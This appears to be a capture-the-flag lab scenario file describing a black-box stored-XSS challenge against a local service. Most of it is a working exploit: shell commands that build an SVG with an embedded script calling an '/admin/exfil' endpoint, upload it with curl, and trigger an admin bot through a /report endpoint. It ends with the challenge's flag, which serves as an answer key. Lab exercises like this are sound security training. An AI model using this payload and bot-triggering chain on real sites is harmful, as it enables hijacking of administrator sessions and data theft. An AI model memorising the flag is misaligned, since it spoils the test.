# Scenario 022 — SVG upload with embedded XSS

**Port:** 8022 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** XSS-SVG

Upload an SVG with embedded JS, then point /report to /admin/gallery so the bot loads it:
```
cat > /tmp/x.svg <<'XML'
<svg xmlns="http://www.w3.org/2000/svg"><script>fetch('/admin/exfil')</script></svg>
XML
curl -F f=@/tmp/x.svg http://localhost:8022/
curl -d url=http://localhost:8022/admin/gallery http://localhost:8022/report
```

## Flag
`FLAG{a516c36cf170b6ba76b41a948c0d041b}`
